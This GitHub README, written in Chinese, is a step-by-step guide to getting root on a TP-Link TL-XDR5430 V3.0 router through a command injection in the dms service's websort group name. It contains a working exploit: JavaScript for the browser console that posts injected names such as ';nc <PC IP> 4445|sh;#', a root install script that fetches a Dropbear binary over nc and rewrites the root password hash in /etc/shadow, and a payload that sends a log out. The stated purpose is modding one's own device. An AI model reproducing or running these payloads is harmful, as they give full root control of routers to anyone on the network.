> **警告：不要擅自在任何视频平台或社交媒体中发布该项目，如果你不想它如果"火了"而导致失效的话**
>
> **路由器型号：TL-XDR5430易展版 V3.0**

# TL-XDR5430易展版 V3.0 使用说明

本仓库只提供不刷机的增量替换文件与操作说明，不提供整机固件、刷机包或设备备份。

涉及的第三方软件只列名称：Ncat、Dropbear、OpenSSL、Git。软件请自行查找并下载，本文不提供任何软件下载链接。

## 一、获取 root 权限

> 适用范围：TL-XDR5430易展版 V3.0，官方固件 1.0.8 Build 240624 Rel.66504。其他型号、硬件版本或固件版本的接口和校验逻辑可能不同，请勿直接套用。以下操作会取得设备最高权限，可能导致保修失效、配置丢失或无法启动，请先备份自己的设备并自行承担风险。

### 1. 权限获取原理

该版本的管理服务 `dms` 在处理网站分组时存在命令注入问题：

1. 管理网页登录后通过 `/stok=<会话令牌>/ds` 接口操作 `behave_manage.websort` 表。
2. 表项的内部名称 `name` 会被传入 `addOrModifyWebsortItem`，最终拼接成 `urlset flush <name>` 形式的 shell 命令。
3. `dms` 以 `root` 身份调用该命令，且没有过滤 `name` 中的分号、管道符等字符，因此可以把系统命令注入到组名中执行。
4. 测试期间，进程列表中可以看到类似 `sh -c urlset flush ;id|nc <电脑IP> 4445;#` 的进程，说明注入的命令由 `root` 执行。

下面的流程只利用这条命令注入安装自己的 Dropbear SSH 登录方式，不需要刷机。

### 2. 准备工作

先登录路由器后台，确认以下信息：

- 路由器后台地址：下文示例为 `192.168.5.2`。如果你的后台地址不同（例如 `192.168.1.1`），请把下文所有 `192.168.5.2` 换成实际地址。
- 电脑在当前局域网的 IPv4 地址：下文示例为 `192.168.5.8`，命令中用 `<电脑IP>` 表示。请从电脑的网络设置中查看实际地址。
- 路由器后台管理员密码。
- 电脑和路由器连接在同一局域网，电脑防火墙允许 Ncat 接收入站连接。
- 安装 Ncat、OpenSSL。软件只列名称，软件请自行查找并下载。
- 仓库的 `增量/files/usr/sbin/dropbearmulti` 保存了实测可用的 Dropbear v2020.81 静态程序。如果从其他来源获取，请确认版本、处理器架构和运行库与本机固件匹配。

#### 如果路由器地址或网段不是 192.168.5.x

仓库的 `增量/files/etc/init.d/dropbear` 默认按 `192.168.5.2`、网段 `192.168.5.0/24` 编写。只要你的路由器不是这个地址，或者局域网网段不是 `192.168.5.0/24`，请在开始安装前编辑电脑上的这个文件：

1. 把 `LANIP=192.168.5.2` 改成 `LANIP=<你的路由器IP>`。
2. 把文件中的两处 `192.168.5.0/24` 改成你的局域网网段，例如 `192.168.1.0/24`。
3. 把启动等待判断中的 `grep -q '192.168.5.2'` 改成 `grep -q '<你的路由器IP>'`。

改完后保存。本文其余命令中的 `192.168.5.2` 也要替换成你的实际路由器地址。若你的路由器正好是 `192.168.5.2` 且网段是 `192.168.5.0/24`，不需要编辑该文件。

### 3. 确认 root 命令可以执行

1. 用浏览器打开 `http://192.168.5.2/` 并登录后台（如果你的后台地址不同，换成实际地址）。
2. 按 `F12` 打开浏览器开发者工具，切换到“网络”页，筛选或查找 `/ds` 请求。找到任意一个请求地址形如 `http://192.168.5.2/stok=<会话令牌>/ds` 的请求，复制其中 `<会话令牌>` 对应的整段内容。该内容已做过 URL 编码，复制后保持原样，不要再次编码。
3. 查看电脑在当前局域网的 IPv4 地址。Windows 可以在命令提示符中执行 `ipconfig`，在无线局域网适配器或以太网适配器的“IPv4 地址”找到；Linux 或 macOS 可以用 `ip addr` 或 `ifconfig`。下文用 `<电脑IP>` 表示这个地址。
4. 打开电脑的 cmd 窗口（Windows 下建议用 cmd；下面的 `<` 重定向在 PowerShell 中不能直接使用）。执行监听命令：

   ```text
   ncat -lv 4445
   ```

   如果 Windows 防火墙弹窗，请允许 Ncat 通过专用网络。监听启动后会一直等待连接，先不要关闭窗口。

5. 回到已登录后台的浏览器页面，打开开发者工具的“控制台”。先执行下面代码，建立请求辅助函数：

   ```javascript
   window.__router = {
     stok: "<会话令牌>",
     pc: "<电脑IP>",
     async ds(body) {
       const r = await fetch(`/stok=${this.stok}/ds`, {
         method: "POST",
         headers: { "Content-Type": "application/json; charset=UTF-8" },
         body: JSON.stringify(body)
       });
       const text = await r.text();
       console.log(text);
       return text;
     },
     add(name) {
       return this.ds({
         method: "add",
         behave_manage: {
           table: "websort",
           name: name,
           para: { text_name: "x", flag: "user", members: ["*example.com"] }
         }
       });
     },
     del(name) {
       return this.ds({ method: "delete", behave_manage: { name: name } });
     }
   };
   console.log("请求辅助函数已就绪");
   ```

   把两个占位符换成自己的值：`<会话令牌>` 换成第 2 步复制的令牌，`<电脑IP>` 换成第 3 步查询到的电脑地址。代码中的引号不要删除。

6. 继续在控制台执行一条测试记录：

   ```javascript
   await __router.add(`;id|nc ${__router.pc} 4445;#`);
   ```

   执行后等待几秒，正常情况下 `ncat` 窗口会收到类似 `uid=0(root) gid=0(root)` 的输出。如果控制台提示会话验证失败，请重新登录后台，重新复制令牌并重新执行第 5 步；如果控制台提示禁止粘贴，请按页面提示手动输入允许粘贴的确认内容后再执行。

7. 收到 `uid=0(root)` 后，立即删除测试记录：

   ```javascript
   await __router.del(`;id|nc ${__router.pc} 4445;#`);
   ```

   测试完成后关闭 4445 的监听窗口；如果它没有在收到数据后自动退出，可按 `Ctrl+C` 结束。

8. 常见排查项：确认后台是 1.0.8 Build 240624 版本；确认电脑和路由器在同一网段；确认 `ncat` 没有被防火墙拦截；确认电脑 IP 没有写成路由器地址；确认操作过程中没有刷新页面或让登录会话过期。管理服务可能因配置重载而重复触发同一条记录，监听端连续多次收到连接属于正常现象。

### 4. 安装 Dropbear 并设置自己的 root 密码

不要使用任何示例密码。下面必须生成你自己的密码哈希。

1. 在电脑上使用 OpenSSL 生成新的 root 密码哈希（软件请自行查找并下载）：

   ```text
   openssl passwd -6
   ```

   按提示输入两次新密码。复制输出的整行哈希，下文用 `<密码哈希>` 表示，不要复制命令提示符或其他文字。密码请自行记住。

2. 在电脑上新建文本文件 `root-install.sh`，内容和下方完全一致；需要把两处 `<电脑IP>` 和一处 `<密码哈希>` 替换成实际值。这个文件必须保存为 LF（Unix）换行。Windows 记事本可能默认使用 CRLF，请使用支持 LF 的编辑器，或在保存时选择 Unix 换行。文件应放在当前工作目录下，后续 Ncat 命令会从这个位置读取它。

   ```sh
   #!/bin/sh
   exec >/tmp/root-install.log 2>&1

   # 接收 Dropbear 程序
   /usr/bin/nc <电脑IP> 4446 > /usr/sbin/dropbearmulti
   [ -s /usr/sbin/dropbearmulti ] || exit 1
   chmod 755 /usr/sbin/dropbearmulti

   # 生成新的 SSH 主机密钥
   rm -f /etc/dropbear_host_rsa /etc/dropbear_host_ecdsa
   /usr/sbin/dropbearmulti dropbearkey -t rsa -f /etc/dropbear_host_rsa >/dev/null
   /usr/sbin/dropbearmulti dropbearkey -t ecdsa -f /etc/dropbear_host_ecdsa >/dev/null

   # 备份原有文件并停用受限制的 psh
   [ -f /etc/profile.vendor-psh.bak ] || cp /etc/profile /etc/profile.vendor-psh.bak
   [ -f /etc/passwd.before-ssh.bak ] || cp /etc/passwd /etc/passwd.before-ssh.bak
   [ -f /etc/shadow.before-ssh.bak ] || cp /etc/shadow /etc/shadow.before-ssh.bak
   sed -i '/\/sbin\/psh/d' /etc/profile

   # 写入自己的 root 密码哈希
   H='<密码哈希>'
   sed -i "s#^root:[^:]*:#root:${H}:#" /etc/passwd
   sed -i "s#^root:[^:]*:#root:${H}:#" /etc/shadow
   chmod 644 /etc/passwd
   chmod 600 /etc/shadow

   # 接收 Dropbear 启动脚本
   /usr/bin/nc <电脑IP> 4447 > /etc/init.d/dropbear
   chmod 755 /etc/init.d/dropbear
   ln -sf /etc/init.d/dropbear /etc/rc.d/S99zdropbear
   sync
   /etc/init.d/dropbear start
   ```

   如果没有改动过 `增量/files/etc/init.d/dropbear`，脚本会使用其中的默认 LAN 地址和网段；如果路由器地址或网段不同，请先按“如果路由器地址或网段不是 192.168.5.x”修改该文件，再继续下一步。

3. 打开三个终端窗口（Windows 建议使用 cmd），分别进入存放本仓库的目录，执行下面三条命令。三条命令要分别运行，每条命令会占用一个窗口等待连接：

   ```text
   ncat -l 4445 --send-only < root-install.sh
   ncat -l 4446 --send-only < 增量/files/usr/sbin/dropbearmulti
   ncat -l 4447 --send-only < 增量/files/etc/init.d/dropbear
   ```

   如果目录路径包含空格，采用 cmd 时请确保当前目录正确，或使用绝对路径引用这三个文件。不要同时只运行一个监听；三个监听都要先启动，再执行下一步。

4. 在浏览器控制台执行安装记录。该记录会连接电脑的 4445 端口，把收到的脚本交给路由器的 `/bin/sh` 执行；脚本内部会再连接 4446 和 4447 端口接收程序与启动脚本：

   ```javascript
   await __router.add(`;nc ${__router.pc} 4445|sh;#`);
   ```

5. 等待几秒，让三个 Ncat 窗口完成发送。随后在电脑上尝试 SSH 登录（将地址换成实际路由器地址）：

   ```text
   ssh -p 2222 root@192.168.5.2
   ```

   登录密码是第 1 步自己设置的新密码。首次连接会询问是否接受主机指纹，确认后输入密码。看到类似 `root@(none):~#` 的提示符即表示成功。

6. SSH 登录成功后，务必删除安装记录，防止以后重复触发：

   ```javascript
   await __router.del(`;nc ${__router.pc} 4445|sh;#`);
   ```

   如果 SSH 登录失败，可在电脑上打开第四个终端监听 4448，并在控制台执行下面代码查看安装日志：

   ```javascript
   await __router.add(`;cat /tmp/root-install.log|nc ${__router.pc} 4448;#`);
   ```

   查看完日志后记得用对应名称删除记录：

   ```javascript
   await __router.del(`;cat /tmp/root-install.log|nc ${__router.pc} 4448;#`);
   ```

   常见失败原因包括：上传的 Dropbear 文件不是本机可执行的静态版本、路由器 LAN 地址与 Dropbear 启动脚本中的地址不一致、三个 Ncat 监听没有提前启动、脚本保存成了 CRLF 换行、电脑防火墙拦截、或旧登录会话已过期。需要重新操作时，先删除旧记录，重新启动必要的监听，再从本节第 4 步继续。

### 5. 本步骤使用的增量文件

仓库的 `增量/files/` 中与 root 相关的文件：

- `增量/files/usr/sbin/dropbearmulti`：Dropbear 多合一程序。
- `增量/files/etc/init.d/dropbear`：Dropbear 启动脚本。
- `增量/files/etc/profile`：已停用受限 `/sbin/psh` 的登录脚本。
- 启动链接：`/etc/rc.d/S99zdropbear -> /etc/init.d/dropbear`。

`/etc/passwd`、`/etc/shadow` 以及新生成的 SSH 主机私钥不会随仓库公开，必须由你在自己的设备上按上面步骤生成。请不要把自己的密码哈希、SSH 主机私钥或设备备份上传到公开仓库。

### 6. root 示例截图

下面是本机 root 登录后的操作示例。第一张是在 SSH 终端中确认 `uid=0(root)` 并查看分区信息；第二张是在文件管理器中查看根目录结构。

![SSH 终端中确认 root 身份与分区的示例截图](images/root-ssh.png)

![root 权限下查看路由器根目录结构的示例截图](images/root-directory.png)

## 二、访问文件夹与文件

### 1. 从 GitHub 获取文件

登录 GitHub 后进入本仓库，直接点击目录或文件即可浏览。需要整包下载时，可在仓库页面选择“Code”下的“Download ZIP”；也可以使用 Git（软件请自行查找并下载）克隆：

```text
git clone <仓库地址>
```

### 2. 仓库目录

- `增量/`：不刷机的替换/新增文件与位置清单。`增量/files/` 内的路径与路由器根目录一一对应，例如 `增量/files/etc/init.d/dms` 对应路由器上的 `/etc/init.d/dms`。目标位置、权限、作用、校验值和安装步骤见 `增量/文件清单.md`。
- `expand.md`：扩展功能的详细说明、增量文件替换步骤和验证方法，具体内容见文内。
- `images/`：README 与 `expand.md` 中使用的示例截图。

### 3. 使用提醒

- 在对路由器做任何替换前，请先自行备份原文件或配置，确认能够承受操作失败的风险。
- `增量/files/` 中的文件必须只复制到型号、硬件版本和固件版本都匹配的设备；不要整目录盲目覆盖到其他设备。
- 请不要把管理后台、SSH 或其它辅助服务端口映射到公网；SSH 应只允许可信的局域网来源访问。
- 请不要把自己设备的密码哈希、主机私钥、设备备份或个人网络信息上传到公开仓库。

## 三、免责声明

### 1. 通用开源免责声明

本仓库中的原创说明、脚本和文件按“现状”提供，不附带任何明示或暗示的担保，包括但不限于适销性、特定用途适用性、不侵权及无错误运行。使用者应自行评估并承担全部风险；因使用、修改、分发、无法使用本仓库内容或操作设备造成的任何直接或间接损失，作者不承担责任。TP-LINK、TL-XDR5430 等商标及原厂固件、网页资源归其权利人所有；Dropbear、Ncat、OpenSSL、Git 等第三方软件归各自作者所有，本仓库不构成对任何第三方作品的再授权，也不代表厂商认可。转载、改编或再分发前，请遵守相应权利人的许可与当地法律。

### 2. 本项目专属免责声明

1. 本项目仅用于本人拥有或获得明确授权管理的设备，禁止用于非法控制、侵犯他人网络或任何违反当地法律的用途。
2. 获取 root、替换系统文件、修改无线参数或擦写 flash 均可能造成保修失效、配置丢失、系统无法启动、校准数据损坏、无线性能下降、断网或硬件损坏；操作前应完整备份，全部后果由操作者自行承担。
3. 本仓库仅提供增量替换文件和说明，不提供刷机固件、设备备份或救砖服务。请在使用前备份自己的原文件和配置；因未备份或误操作导致的数据和设备损失由操作者承担。
4. 修改无线发射参数可能影响合规性、干扰、功耗和发热；请遵守所在地区法规，并自行确认设备散热与供电条件。由此产生的责任由使用者承担。
5. 本项目依赖特定的固件版本、硬件和服务行为，可能因官方升级、配置重置、恢复出厂或服务变化而失效或被修复，不保证持续可用或适用于其他批次。
6. 请遵守本文件开头的传播提醒。请勿将自己设备的密码哈希、SSH 主机私钥、设备备份或个人网络信息上传到公开仓库；因公开传播、泄露凭据、误操作或不当使用造成的后果，作者不承担责任。

---

[继续阅读：expand.md](expand.md)
